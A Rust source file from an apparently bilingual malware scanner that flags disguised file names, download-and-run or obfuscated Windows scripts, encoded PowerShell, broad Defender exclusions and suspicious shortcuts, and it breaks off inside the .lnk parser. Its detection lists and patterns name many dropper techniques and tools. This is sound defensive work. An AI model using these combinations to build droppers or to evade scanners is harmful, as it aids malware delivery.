//! Built-in checks for how malware reaches people (ADR 0004, layer 3): scripts, shortcuts,
//! internet shortcuts and disguised names. None needs a rule pack.
//!
//! Every check here asks for a *combination* (download and run, hidden and run, a script host and
//! a web address), never one keyword, because ordinary admin scripts and shortcuts are common in
//! Downloads and on USB sticks. All findings are "suspicious": the user is asked, nothing is moved
//! on these alone, until the detection report shows them free of false positives (layer 5).

use crate::rules::Severity;
use crate::Finding;

/// Script types read as text.
const SCRIPT_EXT: &[&str] = &["js", "jse", "vbs", "vbe", "wsf", "wsh", "hta", "ps1", "psm1", "bat", "cmd"];
/// Extensions that run code when opened.
const RUNS_EXT: &[&str] = &[
    "exe", "scr", "com", "pif", "cpl", "bat", "cmd", "js", "jse", "vbs", "vbe", "wsf", "hta", "msi", "lnk", "ps1", "jar",
];
/// Extensions people expect to be documents or media.
const LOOKS_SAFE_EXT: &[&str] = &[
    "pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "txt", "rtf", "jpg", "jpeg", "png", "gif", "mp3", "mp4", "zip", "rar",
];
/// Programs that run scripts or commands for a shortcut or a script.
const SCRIPT_HOSTS: &[&str] = &[
    "powershell", "pwsh", "cmd.exe", "mshta", "wscript", "cscript", "rundll32", "regsvr32", "certutil", "bitsadmin", "msiexec",
    "forfiles", "conhost", "curl.exe",
];
/// How scripts fetch something from the internet.
const DOWNLOADS: &[&str] = &[
    "downloadstring", "downloadfile", "downloaddata", "invoke-webrequest", "invoke-restmethod", "iwr ", "start-bitstransfer",
    "bitsadmin", "-urlcache", "msxml2.xmlhttp", "msxml2.serverxmlhttp", "winhttp.winhttprequest", "microsoft.xmlhttp",
    "net.webclient", "urldownloadtofile", "adodb.stream", "curl ", "curl.exe", "wget ",
];
/// How scripts start something else.
const RUNS: &[&str] = &[
    "wscript.shell", "shell.application", "shellexecute", "start-process", "invoke-expression", "iex(", "iex ", "| iex", "|iex",
    "mshta", "rundll32", "regsvr32", "cmd /c", "cmd.exe /c", ".exec(", "eval(", "execute(", "executeglobal", "-encodedcommand",
    "-enc ", "-e ", "start \"\"", "start /b",
];

pub(crate) fn finding(rule: &str, family: &str, vi: &str, en: &str) -> Finding {
    Finding {
        rule: rule.into(),
        family: family.into(),
        severity: Severity::Suspicious,
        message_vi: vi.into(),
        message_en: Some(en.into()),
        auto_quarantine: false,
    }
}

fn ext_of(name: &str) -> String {
    name.rsplit_once('.').map(|(_, e)| e.trim().to_ascii_lowercase()).unwrap_or_default()
}

fn has_web_address(s: &str) -> bool {
    s.contains("http://") || s.contains("https://") || s.contains("ftp://")
}

/// Disguised names: a document extension right before a program extension (`baocao.pdf.exe`,
/// also with spaces in between), and the right-to-left override that flips how a name reads.
pub fn name_findings(name: &str) -> Vec<Finding> {
    let mut out = Vec::new();
    if name.chars().any(|c| matches!(c, '\u{202E}' | '\u{202D}' | '\u{202B}' | '\u{2067}' | '\u{2068}')) {
        out.push(finding(
            "builtin.name_rtl_trick",
            "disguise",
            "Tên tệp có ký tự đảo chiều để giả làm tài liệu: đây là chương trình, đừng mở.",
            "The file name uses a right-to-left character to look like a document: it is a program, do not open it.",
        ));
    }
    let lower = name.to_ascii_lowercase();
    let mut parts = lower.rsplit('.');
    let last = parts.next().unwrap_or("").trim();
    let before = parts.next().map(str::trim).unwrap_or("");
    let more = parts.next().is_some(); // at least name.doc.exe
    // Code modules are named after what they handle ("iterator.zip.js"); only paperwork and pictures
    // in front of .js are a disguise.
    let module = last == "js" && matches!(before, "zip" | "rar" | "txt" | "mp3" | "mp4" | "gif");
    if more && !module && RUNS_EXT.contains(&last) && LOOKS_SAFE_EXT.contains(&before) {
        out.push(finding(
            "builtin.name_double_extension",
            "disguise",
            "Tên tệp giả làm tài liệu nhưng thật ra là chương trình (đuôi kép): đừng mở.",
            "The file name pretends to be a document but it is a program (double extension): do not open it.",
        ));
    }
    out
}

/// Script files (by extension): fetching something and running it, or hiding code and running it.
pub fn script_findings(name: &str, bytes: &[u8]) -> Vec<Finding> {
    let ext = ext_of(name);
    if !SCRIPT_EXT.contains(&ext.as_str()) {
        return Vec::new();
    }
    let head = &bytes[..bytes.len().min(2 * 1024 * 1024)];
    let text = decode_text(head).to_ascii_lowercase();
    let runs = RUNS.iter().any(|k| text.contains(k));
    // Only Windows Script Host runs a .js file on a double click, and only through its own objects.
    // Bundled web and Node code says `eval(` and `atob(` all day and can do nothing there.
    if !runs || (ext == "js" && !windows_script(&text)) {
        return Vec::new();
    }
    let mut out = Vec::new();
    let downloads = has_web_address(&text) && DOWNLOADS.iter().any(|k| text.contains(k));
    // Installers and admin modules also download and run things (PowerShellGet, Windows' own
    // slmgr.vbs, CI image helpers were the false positives on the clean corpus). They are large
    // libraries of functions; droppers are short and do one thing. So a download-and-run finding
    // also needs one strong sign, and is skipped for big function libraries.
    let library = text.matches("function ").count() + text.matches("\nsub ").count() + text.matches("\nprivate sub ").count() >= 10
        || bytes.len() > 1024 * 1024;
    if downloads && !library && strong_download_sign(&text) && !only_official_sites(&text) {
        out.push(finding(
            "builtin.script_download_run",
            "script",
            "Script tải chương trình từ Internet rồi chạy: cách mã độc hay dùng để cài vào máy.",
            "The script downloads a program from the internet and runs it: a common way malware installs itself.",
        ));
    } else if obfuscated(&text) {
        out.push(finding(
            "builtin.script_obfuscated_run",
            "script",
            "Script giấu mã rồi chạy: tệp bình thường không cần làm vậy.",
            "The script hides its code and then runs it: ordinary files have no reason to.",
        ));
    }
    out
}

/// JavaScript that talks to Windows Script Host, or hides that it does (the names are then built from
/// pieces, which web code has no reason to do with `ActiveXObject`).
fn windows_script(text: &str) -> bool {
    let has = |ks: &[&str]| ks.iter().any(|k| text.contains(k));
    // Web libraries keep an ActiveXObject fallback for old Internet Explorer; Windows Script Host has
    // no document, window or modules.
    has(&["wscript."]) || (has(&["activexobject", "wscript", "getobject("]) && !has(&["document.", "window.", "navigator.", "module.exports", "export default", "export{", "export {"]))
}

/// Every address in the script belongs to a maker of common software: what IT scripts that install
/// Chrome or .NET look like. Hosting anyone can upload to (GitHub, cloud storage) is not here.
fn only_official_sites(text: &str) -> bool {
    const SITES: &[&str] = &["google.com", "microsoft.com", "aka.ms", "windowsupdate.com", "mozilla.org", "python.org", "nodejs.org", "adobe.com", "visualstudio.com", "chocolatey.org"];
    // Pages of these companies that carry other people's files.
    const HOSTED: &[&str] = &["drive.google.com", "docs.google.com", "sites.google.com", "storage.google.com", "script.google.com", "marketplace.visualstudio.com"];
    // Help text links anywhere, so a line that only prints or remarks, and fetches nothing, is left
    // out. Every other address counts: one good address must not vouch for a bad one elsewhere.
    let said = |l: &&str| {
        let l = l.trim_start_matches([' ', '\t', '@']);
        !(["echo ", "rem ", "::", "#", "//", "write-host "].iter().any(|p| l.starts_with(p)) && !l.contains(['&', '|', ';', '`', '$', '>']) && !DOWNLOADS.iter().any(|k| l.contains(k)))
    };
    let text = &text.lines().filter(said).collect::<Vec<_>>().join("\n");
    let mut hosts = text.match_indices("://").map(|(i, _)| text[i + 3..].split(|c: char| !(c.is_ascii_alphanumeric() || c == '.' || c == '-')).next().unwrap_or("")).peekable();
    hosts.peek().is_some() && hosts.all(|h| !HOSTED.contains(&h) && SITES.iter().any(|s| h == *s || h.strip_suffix(s).is_some_and(|r| r.ends_with('.'))))
}

/// Checks that do not need a "runs something" word: what the 22/12 measurement showed slipping
/// past `script_findings` (docs/detection). Each is one shape droppers have; where admin scripts
/// use the same command, the form they use is left out (the tests list them).
pub fn script_shape_findings(name: &str, bytes: &[u8]) -> Vec<Finding> {
    let ext = ext_of(name);
    if !SCRIPT_EXT.contains(&ext.as_str()) {
        return Vec::new();
    }
    let head = &bytes[..bytes.len().min(2 * 1024 * 1024)];
    let text = decode_text(head).to_ascii_lowercase();
    let library = text.matches("function ").count() + text.matches("\nsub ").count() + text.matches("\nprivate sub ").count() >= 10
        || bytes.len() > 1024 * 1024;
    let has = |k: &str| text.contains(k);
    let any = |ks: &[&str]| ks.iter().any(|k| text.contains(k));
    let wsh = matches!(ext.as_str(), "js" | "jse" | "vbs" | "vbe" | "wsf" | "wsh" | "hta");
    let mut out = Vec::new();

    // Fetches a file over HTTP and writes it to disk: the job of a downloader, whatever runs it later.
    let http = any(&["msxml2.xmlhttp", "msxml2.serverxmlhttp", "winhttp.winhttprequest", "microsoft.xmlhttp"]);
    let writes = (has("adodb.stream") && has("savetofile")) || (any(&["createtextfile", "opentextfile"]) && any(&["responsetext", "responsebody"]));
    if wsh && http && writes && has_web_address(&text) && !library {
        out.push(finding(
            "builtin.script_download_save",
            "script",
            "Script tải tệp từ Internet về máy: cách mã độc tải phần chính của nó.",
            "The script downloads a file from the internet onto the computer: how malware fetches its main part.",
        ));
    }

    if let Some(f) = data_script(&ext, bytes, &text) {
        out.push(f);
    }

    // Writes a file it carries and starts it.
    let starts = any(&[".run", ".exec", "shellexecute"]);
    if wsh && out.is_empty() && has("adodb.stream") && has("savetofile") && starts && !library {
        out.push(finding(
            "builtin.script_drop_run",
            "script",
            "Script tự ghi một tệp ra máy rồi chạy nó: cách mã độc thả phần chính của mình.",
            "The script writes a file onto the computer and starts it: how malware drops its main part.",
        ));
    }

    // PowerShell started by a script with the code on the line. With `-File` it is the common way to
    // run a scheduled script without a window flashing up.
    let ps_line = |l: &str| {
        let l = l.replace(['"', '\''], " ");
        let words: Vec<&str> = l.split_whitespace().collect();
        l.contains("powershell")
            && !words.iter().any(|w| matches!(*w, "-file" | "-f"))
            && (encoded_command(&words) || words.iter().any(|w| matches!(w.trim_matches(['(', ')', ';', '|', '&']), "iex" | "invoke-expression" | "irm" | "iwr")) || l.contains("downloadstring"))
    };
    if wsh && out.is_empty() && starts && text.lines().any(ps_line) {
        out.push(finding(
            "builtin.script_starts_powershell",
            "script",
            "Script gọi PowerShell chạy mã lấy từ nơi khác hoặc mã bị giấu: cách mã độc khởi động.",
            "The script starts PowerShell with code that is hidden or fetched from elsewhere: how malware starts.",
        ));
    }

    // Instructions read from a blockchain contract, which nobody can take down ("EtherHiding").
    if ext != "js" && has("eth_call") && has_web_address(&text) {
        out.push(finding(
            "builtin.script_blockchain_commands",
            "script",
            "Script lấy lệnh từ một hợp đồng trên blockchain: cách mã độc giữ máy chủ điều khiển không bị gỡ.",
            "The script takes its instructions from a contract on a blockchain: how malware keeps its control server from being taken down.",
        ));
    }

    // Windows Script Host code assembled from character codes or one huge string before it runs.
    // In JavaScript, getObject and createObject are ordinary method names (storage clients, Babel).
    // Linters and compilers list ActiveXObject among the known globals without ever calling it.
    let host_objects = any(&["activexobject(", "activexobject\"]", "activexobject']", "wscript."]) || (ext != "js" && any(&["getobject(", "createobject("]));
    // Office macros and admin scripts write quotes, tabs and line breaks as Chr(34), Chr(9), Chr(13):
    // only other characters count as spelled-out code.
    let chars = text.match_indices("chr(").chain(text.match_indices("chrw(")).filter(|&(i, m)| {
        let arg = text[i + m.len()..].split(')').next().unwrap_or("").trim();
        !matches!(arg, "34" | "39" | "9" | "10" | "13" | "32" | "0")
    });
    let decodes = text.matches("fromcharcode").count() >= 5
        || chars.count() >= 20
        || text.matches("\\x").count() + text.matches("\\u00").count() >= 50;
    let evals = any(&["eval(", "execute(", "execute ", "executeglobal", "new function(", "[\"eval\"]", ".run(", ".exec(", ".run ", ".exec "]);
    let longest = text.split(|c: char| c.is_whitespace() || matches!(c, '"' | '\'' | ';' | '(' | ')' | ',')).map(str::len).max().unwrap_or(0);
    // A saved web page's libraries fall back to ActiveXObject for old Internet Explorer and carry
    // long tables of escapes; Windows Script Host has no document or window.
    let web_page = ext == "js" && !has("wscript.") && any(&["document.", "window.", "navigator."]);
    // VBScript needs no object in sight to be hiding one: Execute(Chr(83) & Chr(101) ...).
    let spelled_vbs = matches!(ext.as_str(), "vbs" | "vbe") && decodes && any(&["execute(", "execute ", "executeglobal", "eval("]);
    let one_line = host_objects && text.lines().any(|l| l.len() >= 50_000);
    if wsh && !web_page && (spelled_vbs || one_line || (host_objects && evals && (decodes || longest >= 5_000))) && out.is_empty() {
        out.push(finding(
            "builtin.script_hidden_host_code",
            "script",
            "Script của Windows Script Host ghép mã từ ký tự rồi chạy: cách giấu mã độc khỏi trình kiểm tra.",
            "A Windows Script Host script builds its code from character codes and runs it: a way to hide malware from scanners.",
        ));
    }

    // PowerShell loading a .NET program from bytes it decoded or downloaded. Loading a file's bytes
    // (ReadAllBytes) is what installers such as Chocolatey do so the file is not locked.
    let loads = any(&["reflection.assembly]::load", "assembly]::load(", "[system.reflection.assembly]::load", "::load([convert]"]);
    if loads && !library && any(&["frombase64string", "downloaddata", "net.webclient", "invoke-webrequest"]) {
        out.push(finding(
            "builtin.script_memory_load",
            "script",
            "Script nạp một chương trình thẳng vào bộ nhớ, không qua tệp: cách mã độc né phần mềm diệt virus.",
            "The script loads a program straight into memory, never as a file: how malware avoids antivirus.",
        ));
    }

    // Telling Windows Defender to look away from where malware lands. IT staff exclude a database
    // folder or one program; nobody honest excludes temp, AppData, Public or a whole drive.
    if !library && text.lines().any(broad_defender_exclusion) {
        out.push(finding(
            "builtin.script_defender_exclusion",
            "script",
            "Script bảo Windows Defender bỏ qua nơi mã độc hay nằm (thư mục tạm, AppData, Public hoặc cả ổ đĩa): dấu hiệu mã độc chuẩn bị cài.",
            "The script tells Windows Defender to skip a place where malware lands (temp, AppData, Public or a whole drive): a sign of malware preparing to install.",
        ));
    }

    // Batch files that start hidden or encoded PowerShell, or abuse certutil and mshta to fetch code.
    if matches!(ext.as_str(), "bat" | "cmd") {
        let line = |f: &dyn Fn(&str) -> bool| text.lines().any(f);
        let hidden_ps = line(&|l| l.contains("powershell") && hidden_powershell(l));
        let certutil = line(&|l| l.contains("certutil") && (l.contains("-decode") || (l.contains("-urlcache") && has_web_address(l))));
        // `mshta vbscript:...ShellExecute(...,"runas",...)` is how batch files ask for administrator rights.
        let mshta = line(&|l| l.contains("mshta") && !l.contains("runas") && (has_web_address(l) || l.contains("vbscript:") || l.contains("javascript:")));
        // `%x:~5,1%` picks one letter out of a variable: a few are normal, hundreds spell out a command.
        if text.matches(":~").count() >= 200 && out.is_empty() {
            out.push(finding(
                "builtin.script_batch_spelled",
                "script",
                "Tệp lệnh ghép từng chữ cái thành câu lệnh để không ai đọc được: tệp bình thường không cần làm vậy.",
                "The batch file spells its commands letter by letter so nobody can read them: ordinary files have no reason to.",
            ));
        }
        if (hidden_ps || certutil || mshta) && out.is_empty() {
            out.push(finding(
                "builtin.script_batch_launcher",
                "script",
                "Tệp lệnh chạy PowerShell ẩn, hoặc dùng certutil/mshta để lấy mã: cách mã độc khởi động.",
                "The batch file starts hidden PowerShell, or uses certutil or mshta to fetch code: how malware starts.",
            ));
        }
    }
    out
}

/// A script that is a wrapper around data: a program pasted behind a few lines of script, a file that
/// is nearly all encoded text, one line nobody could have typed.
fn data_script(ext: &str, bytes: &[u8], text: &str) -> Option<Finding> {
    let hidden = |rule: &str| {
        Some(finding(
            rule,
            "script",
            "Gần như cả script là dữ liệu bị mã hoá chứ không phải lệnh: cách mã độc giấu chương trình bên trong.",
            "Nearly all of the script is encoded data, not commands: how malware hides a program inside.",
        ))
    };
    let size = bytes.len();
    let utf16 = bytes.starts_with(&[0xFF, 0xFE]) || bytes.starts_with(&[0xFE, 0xFF]);
    // Bytes that look like a packed program. Text, in any language, stays far below.
    if size >= 50 * 1024 && !utf16 && ext != "js" && crate::pe::entropy(&bytes[..size.min(8 << 20)]) >= 7.5 {
        return hidden("builtin.script_binary_inside");
    }
    let encoded = |b: &[u8]| {
        let n = b.iter().filter(|c| c.is_ascii_alphanumeric() || matches!(c, b'+' | b'/' | b'=')).count();
        n * 100 >= b.len() * 93
    };
    // Word lists and data tables are not scripts; a .js of data (a font, a map) never touches Windows.
    let runs_on_windows = ext != "js" || windows_script(text);
    if size >= 100 * 1024 && !utf16 && runs_on_windows && encoded(bytes) {
        return hidden("builtin.script_encoded_payload");
    }
    // PowerShell pasted from a fake "verify you are human" page: one line, one endless word.
    let word = text.split(|c: char| c.is_whitespace() || matches!(c, '"' | '\'' | ';' | '(' | ')' | ',')).map(str::len).max().unwrap_or(0);
    let signature = text.contains("sig # begin signature block");
    if matches!(ext, "ps1" | "psm1") && !signature && word >= 5_000 && word * 2 >= text.len() && text.lines().count() <= 20 {
        return hidden("builtin.script_encoded_payload");
    }
    // Pictures in a web page's markup are long too.
    if ext == "hta" && word >= 1_500 && !text.contains("data:image") && !text.contains("data:font") {
        return hidden("builtin.script_encoded_payload");
    }
    None
}

/// One line that adds a Defender exclusion for a place any program can write to, a whole drive, or
/// every program or script by extension.
fn broad_defender_exclusion(line: &str) -> bool {
    let Some(at) = line.find("add-mppreference") else { return false };
    let args = &line[at..];
    if args.contains("-exclusionextension") {
        return RUNS_EXT.iter().any(|e| args.split(|c: char| !c.is_ascii_alphanumeric()).any(|w| w == *e));
    }
    if !args.contains("-exclusionpath") && !args.contains("-exclusionprocess") {
        return false;
    }
    let places = ["%temp%", "%tmp%", "$env:temp", "$env:tmp", "\\temp", "%appdata%", "$env:appdata", "%localappdata%", "$env:localappdata", "\\appdata\\", "\\users\\public", "%public%", "$env:public"];
    if places.iter().any(|p| args.contains(p)) {
        return true;
    }
    // A bare drive, a home folder or all of ProgramData: nothing named after it.
    args.split([' ', '\'', '"', ',', '(', ')', ';', '@']).any(|w| {
        let w = w.trim_end_matches(['\\', '*']);
        matches!(w, "%systemdrive%" | "$env:systemdrive" | "%userprofile%" | "$env:userprofile" | "%programdata%" | "$env:programdata" | "c:\\programdata" | "c:\\users")
            || (w.len() == 2 && w.ends_with(':') && w.as_bytes()[0].is_ascii_alphabetic())
    })
}

/// A command an installer runs. Setup programs start hidden PowerShell with a script file, change
/// the firewall and open a web page at the end; none of that counts. Code that is encoded on the
/// line, or fetched from the web and run, does.
pub(crate) fn installer_command(line: &str) -> Vec<Finding> {
    let line = clip(line, 64 * 1024);
    let l = line.to_ascii_lowercase();
    // The programs that can fetch and run, as words of the command: product names and web pages in an
    // installer's properties are full of "http", "curl" and "-e".
    let words: Vec<&str> = line.split(|c: char| c.is_whitespace() || matches!(c, '&' | '|' | ';' | '(' | ')')).filter(|w| !w.is_empty()).map(|w| w.trim_matches(['"', '\''])).collect();
    let calls = |tools: &[&str]| words.iter().any(|w| {
        let w = w.rsplit(['\\', '/']).next().unwrap_or(w).to_ascii_lowercase();
        tools.contains(&w.strip_suffix(".exe").unwrap_or(&w))
    });
    let encoded = calls(&["powershell", "pwsh"]) && words.windows(2).any(|w| {
        let flag = w[0].to_ascii_lowercase();
        matches!(flag.as_str(), "-e" | "-ec" | "-enc" | "-encodedcommand" | "/enc" | "/e") && decode_command(w[1]).is_some_and(|script| hidden_script(&script))
    });
    let web = has_web_address(&l) && !only_official_sites(&l);
    let fetches = web && strong_download_sign(&l)
        && ((calls(&["powershell", "pwsh"]) && ["downloadstring", "downloadfile", "downloaddata", "invoke-webrequest", "invoke-restmethod", "iwr ", "irm ", "start-bitstransfer"].iter().any(|k| l.contains(k)))
            || (calls(&["curl", "wget", "bitsadmin"]) && words.iter().rposition(|w| w.to_ascii_lowercase().starts_with("http") || w.to_ascii_lowercase().contains("=http")) > words.iter().position(|w| ["curl", "wget", "bitsadmin"].iter().any(|t| w.to_ascii_lowercase().trim_end_matches(".exe").ends_with(t))))
            || (calls(&["certutil"]) && l.contains("urlcache")));
    let page = calls(&["mshta"]) && web;
    if !(encoded || fetches || page) {
        return Vec::new();
    }
    vec![finding(
        "builtin.installer_fetches_code",
        "script",
        "Lệnh này lấy mã từ Internet hoặc chạy mã bị giấu: trình cài đặt bình thường không cần làm vậy.",
        "The command fetches code from the internet or runs code that is hidden: an ordinary installer has no need to.",
    )]
}

/// The script behind PowerShell's `-EncodedCommand`: base64 of UTF-16 text. `None` for a word that is
/// something else: every other byte of a script is zero, of other data one in 256 is.
fn decode_command(w: &str) -> Option<String> {
    let value = |c: u8| b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/".iter().position(|&x| x == c).map(|p| p as u32);
    let mut sixes = w.trim_end_matches('=').bytes().map(value).collect::<Option<Vec<u32>>>().filter(|s| s.len() >= 16)?;
    sixes.resize(sixes.len().next_multiple_of(4), 0);
    let bytes: Vec<u8> = sixes.as_chunks::<4>().0.iter().flat_map(|c| (c[0] << 18 | c[1] << 12 | c[2] << 6 | c[3]).to_be_bytes().into_iter().skip(1)).collect();
    let units: Vec<u16> = bytes.as_chunks::<2>().0.iter().map(|c| u16::from_le_bytes(*c)).collect();
    let plain = units.iter().filter(|&&u| u < 256).count();
    (plain * 10 >= units.len() * 3).then(|| String::from_utf16_lossy(&units))
}

/// Whether a decoded script is hidden for a reason. Installers encode ordinary clean-up scripts only
/// to get them through the command line in one piece; this asks for what nobody does in the open:
/// fetching, running text, loading code into memory, silencing Defender, or hiding once more.
fn hidden_script(script: &str) -> bool {
    let s = script.to_lowercase();
    let words = [
        "invoke-expression", "frombase64string", "-encodedcommand", "reflection.assembly", "assembly]::load", "add-mppreference", "set-mppreference",
        "tcpclient", "virtualalloc", "getdelegateforfunctionpointer", "[char]", "mshta", "scriptblock]::create", "-join''", "-join ''",
    ];
    let runs_text = s.split(|c: char| !c.is_ascii_alphanumeric()).any(|w| matches!(w, "iex" | "irm" | "iwr"));
    // Names cut in pieces so that no scanner reads them: 'i'+'ex', i`e`x, "{1}{0}"-f'ex','i'.
    let shuffled = s.match_indices("}{").any(|(i, _)| {
        let digit = |at: Option<&u8>| at.filter(|c| c.is_ascii_digit()).copied();
        matches!((digit(s.as_bytes().get(i.wrapping_sub(1))), digit(s.as_bytes().get(i + 2))), (Some(a), Some(b)) if a > b)
    });
    let cut = shuffled || s.matches("'+'").count() >= 3 || s.matches('`').count() >= 10;
    // Whatever fetches it: an address nobody was shown, or a program on a computer without a name.
    let web = has_web_address(&s) && !only_official_sites(&s);
    let share = s.match_indices("\\\\").any(|(i, _)| {
        let host = s[i + 2..].split(['\\', '\'', '"', ' ', '@']).next().unwrap_or("");
        host.split('.').count() == 4 && host.split('.').all(|p| p.parse::<u8>().is_ok())
    });
    let fetches = DOWNLOADS.iter().any(|k| s.contains(k)) && !(has_web_address(&s) && !web);
    runs_text || cut || web || share || fetches || words.iter().any(|w| s.contains(w))
}

/// `-enc` and its short forms followed by base64.
fn encoded_command(words: &[&str]) -> bool {
    words.windows(2).any(|w| {
        matches!(w[0], "-e" | "-ec" | "-enc" | "-encodedcommand" | "/enc" | "/e")
            && w[1].len() >= 16
            && w[1].bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'='))
    })
}

/// One batch line that starts PowerShell out of sight with the code on the line itself, or with it
/// encoded. A hidden window with `-File` is how scheduled admin scripts run.
fn hidden_powershell(line: &str) -> bool {
    let words: Vec<&str> = line.split_whitespace().map(|w| w.trim_matches(['"', '\''])).collect();
    let encoded = encoded_command(&words);
    let hidden = words.windows(2).any(|w| w[1].starts_with("hidden") && ["-w", "-win", "-windowstyle", "/w"].contains(&w[0]));
    let from_file = words.iter().any(|w| matches!(*w, "-file" | "-f" | "/file"));
    encoded || (hidden && !from_file)
}

/// What separates a dropper from an installer script: it runs what it fetched without saving it
/// (IEX / eval of the response), fetches from a bare IP address, fetches a program file directly,
/// or drops into a temp or public folder and starts it there, or hides its window.
fn strong_download_sign(text: &str) -> bool {
    // An address longer than this is none, and looking for its end from every "http" of a crafted
    // file would be quadratic.
    let from = |i: usize| clip(&text[i..], 2048);
    let runs_fetched = (text.contains("downloadstring") || text.contains("responsetext") || text.contains("invoke-restmethod") || text.contains("irm "))
        && ["iex", "invoke-expression", "eval(", "execute(", "executeglobal"].iter().any(|k| text.contains(k));
    let bare_ip = text.match_indices("http").any(|(i, _)| {
        let rest = from(i);
        let host = rest.split("://").nth(1).unwrap_or("").split(['/', ':', '"', '\'', ' ', ')']).next().unwrap_or("");
        host.split('.').count() == 4 && host.split('.').all(|p| !p.is_empty() && p.len() <= 3 && p.bytes().all(|b| b.is_ascii_digit()))
    });
    let program_url = text.match_indices("http").any(|(i, _)| {
        let url = from(i).split(['"', '\'', ' ', ')', '\n', '\r', '<']).next().unwrap_or("");
        ["exe", "scr", "dll", "hta", "vbs", "js", "ps1", "bat", "cmd", "msi", "jar"].iter().any(|e| url.ends_with(&format!(".{e}")))
    });
    let drops = ["%temp%", "$env:temp", "%appdata%", "$env:appdata", "\\users\\public", "%public%", "getspecialfolder(2)", "c:\\programdata"].iter().any(|k| text.contains(k));
    let hidden = ["-w hidden", "-windowstyle hidden", ", 0, false", ",0,false", ", 0)", ",0)"].iter().any(|k| text.contains(k));
    runs_fetched || bare_ip || program_url || drops || hidden
}

/// Hidden code: a long base64 run with a decoder, or code assembled from hundreds of characters.
fn obfuscated(text: &str) -> bool {
    let decoder = ["frombase64string", "atob(", "-encodedcommand", "base64decode", "certutil -decode"].iter().any(|k| text.contains(k))
        || text.contains("-enc ");
    let mut run = 0usize;
    let mut longest = 0usize;
    for b in text.bytes() {
        if b.is_ascii_alphanumeric() || b == b'+' || b == b'/' || b == b'=' {
            run += 1;
            longest = longest.max(run);
        } else {
            run = 0;
        }
    }
    let char_codes = text.matches("chr(").count() + text.matches("chrw(").count() >= 80 || text.matches("fromcharcode").count() >= 20;
    (decoder && longest >= 400) || char_codes
}

/// Text as a script engine would read it: UTF-16 (with a byte-order mark) or bytes as Latin-1.
fn decode_text(b: &[u8]) -> String {
    let utf16 = |rest: &[u8], le: bool| {
        let units: Vec<u16> = rest.as_chunks::<2>().0.iter().map(|c| if le { u16::from_le_bytes(*c) } else { u16::from_be_bytes(*c) }).collect();
        String::from_utf16_lossy(&units)
    };
    if let Some(rest) = b.strip_prefix(&[0xFF, 0xFE]) {
        return utf16(rest, true);
    }
    if let Some(rest) = b.strip_prefix(&[0xFE, 0xFF]) {
        return utf16(rest, false);
    }
    b.iter().map(|&c| c as char).collect()
}

fn clip(s: &str, max: usize) -> &str {
    &s[..s.floor_char_boundary(max)]
}

/// Internet shortcuts (.url) that open a program from a network share or another computer.
pub fn url_findings(name: &str, bytes: &[u8]) -> Vec<Finding> {
    if ext_of(name) != "url" {
        return Vec::new();
    }
    let text = decode_text(&bytes[..bytes.len().min(64 * 1024)]).to_ascii_lowercase();
    let Some(url) = text.lines().find_map(|l| l.trim().strip_prefix("url=")) else { return Vec::new() };
    let url = url.trim();
    let remote_place = url.starts_with("file://") || url.starts_with("\\\\") || url.starts_with("search-ms:") || url.starts_with("smb:");
    let program = RUNS_EXT.iter().any(|e| url.trim_end_matches(['/', '"']).ends_with(&format!(".{e}")));
    if (remote_place && (program || url.starts_with("search-ms:"))) || (url.starts_with("http") && program && url.contains("webdav")) {
        return vec![finding(
            "builtin.url_remote_program",
            "shortcut",
            "Lối tắt Internet mở một chương trình từ máy khác: cách mã độc hay dùng để chạy.",
            "This internet shortcut opens a program from another computer: a common way to start malware.",
        )];
    }
    Vec::new()
}

// ---- Windows shortcuts (.lnk), [MS-SHLLINK] ----

const LNK_CLSID: [u8; 16] = [0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46];

/// What a shortcut runs: the target as far as it can be read, and its arguments.
#[derive(Debug, Default, PartialEq, Eq)]
pub struct Lnk {
    pub target: String,
    pub arguments: String,
}

/// Reads a .lnk file (whatever its name): the target path (from LinkInfo, the relative path and
/// the names in the ID list) and the command-line arguments. `None` if it is not a shell link.
pub fn parse_lnk(b: &[u8]) -> Option<Lnk> {
    if b.len() < 76 || b[0..4] != [0x4C, 0, 0, 0] || b[4..20] != LNK_CLSID {
        return None;
    }
    let u16_at = |p: usize| b.get(p..p + 2).map(|s| u16::from_le_bytes([s[0], s[1]]) as usize);
    let u32_at = |p: usize| b.get(p..p + 4).map(|s| u32::from_le_bytes([s[0], s[1], s[2], s[3]]) as usize);
    let flags = u32_at(0x14)?;
    let unicode = flags & 0x80 != 0;
    let mut pos = 76usize;
    let mut target = String::new();
    if flags & 0x01 != 0 {
        let size = u16_at(pos)?;
        let idlist = b.get(pos + 2..pos + 2 + size)?;
        target.push_str(&printable_runs(idlist));
        pos += 2 + size;
    }
    if flags & 0x02 != 0 {
        let size = u32_at(pos)?;
        let info = b.get(pos..pos + size)?;
        if info.len() >= 28 && u32_at(pos + 8)? & 1 != 0 {
            let off = u32_at(pos + 16)?;
            if let Some(s) = info.get(off..) {
                let end = s.iter().position(|&c| c == 0).unwrap_or(s.len());
                target.push(' ');
                target.push_str(&s[..end].iter().map(|&c| c as char).collect::<String>());
            }
        }
        pos += size;
    }
    let mut strings = Vec::new();
    for bit in [0x04, 0x08, 0x10, 0x20, 0x40] {
        if flags & bit == 0 {
            strings.push(String::new());
            continue;
        }
        let count = u16_at(pos)?;
        pos += 2;
        let s = if unicode {
            let raw = b.get(pos..pos + count * 2)?;
            pos += count * 2;
            String::from_utf16_lossy(&raw.as_chunks::<2>().0.iter().map(|c| u16::from_le_bytes(*c)).collect::<Vec<_>>())
        } else {
            let raw = b.get(pos..pos + count)?;
            pos += count;
            raw.iter().map(|&c| c as char).collect()
        };
        strings.push(s);
    }
    // NAME, RELATIVE_PATH, WORKING_DIR, ARGUMENTS, ICON_LOCATION
    target.push(' ');
    target.push_str(&strings[1]);
    // Extra data blocks: one may name the target again, with %variables%. Shortcuts that hide what
    // they start fill in nothing else.
    for _ in 0..32 {
        let Some(size) = u32_at(pos).filter(|&s| s >= 8) else { break };
        if u32_at(pos + 4) == Some(0xA000_0001)
            && let Some(wide) = b.get(pos + 8 + 260..pos + 8 + 260 + 520)
        {
            let units: Vec<u16> = wide.as_chunks::<2>().0.iter().map(|c| u16::from_le_bytes(*c)).take_while(|&c| c != 0).collect();
